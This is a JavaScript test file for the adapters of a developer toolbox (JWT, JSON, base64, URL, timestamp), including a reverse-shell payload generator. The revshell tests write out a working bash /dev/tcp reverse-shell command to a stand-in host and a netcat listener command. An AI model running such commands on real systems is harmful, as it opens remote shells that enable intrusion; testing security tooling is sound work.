import { beforeAll, describe, expect, it } from 'vitest'
import { ADAPTER_LOADERS, loadAdapter } from '../adapters.js'
import { parseBlockBody, serializeBlock } from '../blockFormat.js'
import { formatJSON } from '../../utils/jwtDecoder.js'
import { REVERSE_SHELL_WARNING, listenerCommands, reverseShellPayloads } from '../../utils/reverseShellGenerator.js'

const b64url = (obj) => btoa(JSON.stringify(obj)).replace(/=+$/, '').replace(/\+/g, '-').replace(/\//g, '_')
const header = { alg: 'HS256', typ: 'JWT' }
const payload = { sub: '1' }
const TOKEN = `${b64url(header)}.${b64url(payload)}.sig`

const PILOTS = ['base64', 'json', 'jwt', 'revshell', 'timestamp', 'url']
const ADAPTERS = {}

beforeAll(async () => {
  for (const slug of PILOTS) ADAPTERS[slug] = await loadAdapter(slug)
})

describe('pilot adapters', () => {
  it('every pilot is registered and gives an empty output for its defaults', () => {
    expect(Object.keys(ADAPTER_LOADERS)).toEqual(expect.arrayContaining(PILOTS))
    for (const slug of PILOTS) {
      const adapter = ADAPTERS[slug]
      expect(adapter.slug).toBe(slug)
      expect(adapter.run(adapter.defaults)).toEqual({ output: '' })
    }
  })

  it('jwt decodes header and payload', () => {
    expect(ADAPTERS.jwt.run({ token: TOKEN })).toEqual({
      output: `Header\n${formatJSON(header)}\n\nPayload\n${formatJSON(payload)}`,
    })
    expect(ADAPTERS.jwt.run({ token: 'a.b' }).error).toContain('Expected 3 parts')
    expect(ADAPTERS.jwt.run({ token: '' })).toEqual({ output: '' })
  })

  it('json formats and minifies', () => {
    expect(ADAPTERS.json.run({ text: '{"a":1}', mode: 'format' })).toEqual({ output: '{\n  "a": 1\n}' })
    expect(ADAPTERS.json.run({ text: '{\n "a": 1\n}', mode: 'minify' })).toEqual({ output: '{"a":1}' })
    expect(ADAPTERS.json.run({ text: '{', mode: 'format' }).error).toBeTruthy()
    expect(ADAPTERS.json.run({ text: '{', mode: 'minify' }).error).toBeTruthy()
  })

  it('base64 says when valid input decodes to binary data', () => {
    expect(ADAPTERS.base64.run({ text: 'rO0ABXQ=', mode: 'decode' })).toEqual({ error: 'This is valid Base64, but it holds binary data, not text' })
  })

  it('base64 encodes long text', () => {
    const { output } = ADAPTERS.base64.run({ text: 'a'.repeat(300000), mode: 'encode' })
    expect(output).toBe('YWFh'.repeat(100000))
  })

  it('base64 round-trips UTF-8', () => {
    expect(ADAPTERS.base64.run({ text: 'héllo', mode: 'encode' })).toEqual({ output: 'aMOpbGxv' })
    expect(ADAPTERS.base64.run({ text: 'aMOpbGxv', mode: 'decode' })).toEqual({ output: 'héllo' })
    expect(ADAPTERS.base64.run({ text: '%', mode: 'decode' })).toEqual({ error: 'Invalid Base64 input' })
  })

  it('url encodes and decodes', () => {
    expect(ADAPTERS.url.run({ text: 'a b&c', mode: 'encode' })).toEqual({ output: 'a%20b%26c' })
    expect(ADAPTERS.url.run({ text: 'a%20b%26c', mode: 'decode' })).toEqual({ output: 'a b&c' })
    expect(ADAPTERS.url.run({ text: '%E0%A4%A', mode: 'decode' })).toEqual({ error: 'Invalid URL encoding' })
  })

  it('timestamp prints the ISO and UTC lines', () => {
    expect(ADAPTERS.timestamp.run({ value: '1700000000' })).toEqual({
      output: '2023-11-14T22:13:20.000Z\nTue, 14 Nov 2023 22:13:20 GMT',
    })
    expect(ADAPTERS.timestamp.run({ value: 'abc' }).error).toBeTruthy()
  })

  describe('revshell', () => {
    const input = { payload: 'Bash TCP (simple)', lhost: '10.0.0.5', lport: '4444', listener: 'netcat' }

    it('fills the payload and the listener', () => {
      expect(ADAPTERS.revshell.run(input)).toEqual({
        output: `WARNING: ${REVERSE_SHELL_WARNING}\nbash -i >& /dev/tcp/10.0.0.5/4444 0>&1\n\nListener\nnc -lvnp 4444`,
      })
      expect(ADAPTERS.revshell.run({ ...input, payload: 'nope' }).error).toBeTruthy()
    })

    it('keeps $ patterns in LHOST and LPORT literal', () => {
      expect(ADAPTERS.revshell.run({ ...input, lhost: 'a$&b', lport: "$'1$`" })).toEqual({
        output: `WARNING: ${REVERSE_SHELL_WARNING}\n` + "bash -i >& /dev/tcp/a$&b/$'1$` 0>&1\n\nListener\nnc -lvnp $'1$`",
      })
      expect(ADAPTERS.revshell.run({ ...input, lhost: '$$' }).output).toContain('/dev/tcp/$$/4444')
    })

    it('offers every payload and listener in catalog order', () => {
      const [payloadField, , , listenerField] = ADAPTERS.revshell.fields
      const names = Object.values(reverseShellPayloads).flatMap((c) => c.payloads.map((p) => p.name))
      expect(payloadField.kind).toBe('select')
      expect(payloadField.options).toEqual(names)
      expect(listenerField.kind).toBe('select')
      expect(listenerField.options).toEqual(Object.keys(listenerCommands))
    })

    it('socat output survives a block round trip', () => {
      const full = { ...input, listener: 'socat' }
      const { output } = ADAPTERS.revshell.run(full)
      expect(output).toContain('`tty`')
      const lines = serializeBlock('revshell', { input: full, output }).split('\n')
      const parsed = parseBlockBody(lines.slice(1, -1).join('\n'))
      expect(parsed).toEqual({ ok: true, input: full, output })
    })
  })
})
